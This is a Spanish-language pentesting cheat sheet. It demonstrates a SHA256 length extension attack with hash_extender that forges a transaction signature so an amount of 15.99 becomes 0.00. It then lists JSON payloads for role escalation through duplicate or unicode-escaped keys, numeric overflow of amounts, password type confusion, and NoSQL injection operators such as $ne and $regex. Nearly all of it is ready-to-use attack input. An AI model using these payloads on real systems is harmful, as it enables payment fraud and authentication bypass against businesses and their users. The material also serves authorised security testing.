# 🦕 ꧁𓊈Logica de Negocio, Crypto y Mas𓊉꧂
**`⃤⃞⃟⃤`** Length Extension Attack.
### Request Normal.
<img width="1250" height="322" alt="image" src="https://github.com/user-attachments/assets/75fd5b8d-e9db-4c7e-9690-8609ed4f824f" />


```kotlin
# Para saber los bytes de la contrasena:
* --secret-min=1 --secret-max=64
* La flag -a es donde va el parametro a modificar, la aplicacion puede tomar el primer parametro o el segundo.
---------------------------------------------------------------------------------------------------------------------------
# Usando hash_extender para el ataque con la siguiente estructura para SHA256 y la contrasena de 11 bytes.
* Para probar todos los algoritmos -f all
----------------------------------------------------------------------------------------------------------------------------
./hash_extender -d 'transaction_id=97a57c06588fd7ab91cea2a500e3177d&amount=15.99' -s '5fa953dca974a21c665c86c6bf20063700ae90d0b19be9a0335b4b441bf6437b' -a '&amount=0.00' -f sha256 --secret=11 --out-data-format=html
Type: sha256
Secret length: 11
New signature: d3aed598f76b897dd121e56f82652ded41c9b4ed151966f41c4d09ca0f4ceaa8 <<< Nueva firma para el parametro sign
New string: transaction%5fid%3d97a57c06588fd7ab91cea2a500e3177d%26amount%3d15%2e99%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%028%26amount%3d0%2e00
```
### En Cyberchef la Siguiente Configuracion.
<img width="1389" height="765" alt="image" src="https://github.com/user-attachments/assets/70d95660-33b2-4cff-83fc-72cd3adf608e" />

### Request Exitosa (cambiar el & por %26 para evitar errores).
<img width="1440" height="437" alt="image" src="https://github.com/user-attachments/assets/bc11ee00-55c3-4ba4-b4e7-3fc3d73117c3" />
https://github.com/iagox86/hash_extender
⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘⫘

**`⃤⃞⃟⃤`** Vulnerabilidades JSON.

```asm
{"role": "user", "Role": "admin"}
{"role": "user"} {"role": "admin"}
{"role": "user", "\u0072ole": "admin"}
{"user": {"role": "user", "role": "admin"}}
{"role": "user", "role\ud800": "admin"}
{"username": ["admin"], "role": "user"}
{"role": "user", /* "role": "admin", */ "x": 1}
{"role":"user","role":["admin"]}
{"id":1,"id":"2"}
{"amount": 9007199254740993}
{"amount": 999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999}
{"amount": 1.0}
{"amount": 1E2}
{"amount": -0}
{"amount": 1e400}
{"amount": NaN}
{"amount":2147483648}
{"amount":9223372036854775808}
{"amount":1e-400}
{"amount":0.30000000000000004}
{"amount":+100}
{"amount":0100}
{"password":true}
{"password":0}
{"password":null}
{"password":[]}
{"password": ""}
{"password": false}
{"password": [""]}
{"password": 1}
{"password": 1.0}
{"password": "0"}
{"password": "0e12345"}
{"password": {}}
{"password": {"$ne": null}}
{"password": {"$gt": ""}}
{"password": {"$regex": ".*"}}
```
